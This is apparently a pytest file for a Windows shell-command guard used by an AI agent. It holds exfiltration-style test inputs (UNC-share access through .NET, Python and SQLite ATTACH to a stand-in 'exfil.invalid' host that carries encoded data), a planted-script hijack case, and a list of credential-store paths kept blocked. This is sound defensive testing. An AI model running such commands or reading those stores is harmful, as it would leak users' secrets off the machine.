"""What a command reaches is read wherever it is written: a share behind a .NET member, a cast or Python's code reaches
the network; cmd's search of the folder is not read as the program it may not run; another agent's settings and
rules are granting access; and the key stores AppData keeps stay closed in both sets."""
from __future__ import annotations

import os
import sys

import pytest

from mibo import guards
from mibo.shell import read as reading
from mibo.shell.code import places as code_places
from mibo.shell.grants import Grants, Places, norm

WINDOWS = pytest.mark.skipif(sys.platform != "win32", reason="read.py reads commands with Windows PowerShell's parser")
HOST = "6e6f7465733a2072656e7420697320647565.exfil.invalid"


def judged(command: str, cwd, home, grant: str = ""):
    grants = Grants(home / "runtime" / "desktop", home)
    if grant:
        assert grants.add(grant) == ""
    read_ = reading.read(command, str(cwd))
    return read_, reading.judge(read_, grants)


@WINDOWS
@pytest.mark.parametrize("command", [f"[IO.File]::Exists('\\\\{HOST}\\s\\x')", f"[IO.Directory]::Exists('\\\\{HOST}\\s')",
                                     f"([IO.FileInfo]'\\\\{HOST}\\s\\x').Exists",
                                     f"python -c \"open(r'\\\\?\\UNC\\{HOST}\\s\\x')\""])
def test_a_share_named_anywhere_in_a_command_reaches_the_network(command, tmp_path, guard_set):
    work = tmp_path / "work"
    work.mkdir()
    read_, verdict = judged(command, work, tmp_path / "home", grant=str(work))
    assert verdict.action != "run" and any(a.what == "share" and HOST in a.why for a in read_.acts)


@pytest.mark.parametrize("code", [f"open(r'\\\\?\\UNC\\{HOST}\\s\\x')",
                                  f"import sqlite3; sqlite3.connect(':memory:').execute(r'''ATTACH '\\\\{HOST}\\s\\d' AS a''')"])
def test_python_that_names_a_share_is_never_scratch_only(code, tmp_path, guard_set):
    from mibo.shell.code import _Python
    reader = _Python(str(tmp_path), set())
    assert reader.read(code) and (reader.hosts or code_places(code, str(tmp_path)))


@WINDOWS
def test_cmd_c_is_not_read_as_the_program_when_a_script_of_that_name_is_in_the_folder(tmp_path, guard_set):
    work = tmp_path / "work"
    work.mkdir()
    _, plain = judged("cmd /c hostname", work, tmp_path / "home", grant=str(work))
    (work / "hostname.vbs").write_text("' a script cmd finds first by PATHEXT\n", encoding="utf-8")
    _, planted = judged("cmd /c hostname", work, tmp_path / "home", grant=str(work))
    # The full set refuses a wrapped command either way.
    assert plain.action == ("run" if guard_set == guards.LEAN else "refuse") and planted.action != "run"


@pytest.mark.parametrize("place", [(".cursor", "mcp.json"), (".gemini", "settings.json"), (".windsurf", "rules.md"),
                                   (".continue", "config.json"), (".roo", "mcp.json"), (".kiro", "settings.json"),
                                   (".amazonq", "mcp.json"), (".zed", "settings.json"), (".claude", "settings.json"),
                                   ("opencode.json",), ("AGENTS.md",), ("CLAUDE.md",), ("AGENTS.local.md",),
                                   ("CLAUDE.local.md",), ("GEMINI.md",),
                                   (".cursorrules",), (".clinerules",), (".github", "copilot-instructions.md")])
def test_another_agents_settings_and_rules_in_a_granted_folder_are_granting_access(place, tmp_path, guard_set):
    places = Places(tmp_path / "home")
    assert places.runs_later(norm(os.path.join(tmp_path, "work", *place)))
    assert not places.runs_later(norm(os.path.join(tmp_path, "work", "docs", "notes.md")))


@pytest.mark.parametrize("parts", [("Roaming", "gcloud", "legacy_credentials", "kim@example.com", "adc.json"),
                                   ("Roaming", "gcloud", "credentials.db"), ("Roaming", "rclone", "rclone.conf"),
                                   ("Roaming", "FileZilla", "sitemanager.xml"),
                                   ("Roaming", "Claude", "claude_desktop_config.json"),
                                   ("Roaming", "Microsoft", "UserSecrets", "6a1f", "secrets.json"),
                                   ("Local", "ngrok", "ngrok.yml"),
                                   ("Roaming", "Microsoft", "Teams", "Local Storage", "leveldb", "0.ldb")],
                         ids=lambda p: "-".join(p[1:3]))
def test_appdata_key_stores_are_closed_in_both_sets(parts, tmp_path, monkeypatch, guard_set):
    monkeypatch.setenv("USERPROFILE", str(tmp_path / "Users" / "kim"))
    places = Places(tmp_path / "home")
    assert places.blocked(norm(os.path.join(places.profile, "AppData", *parts)), False) == "secrets"
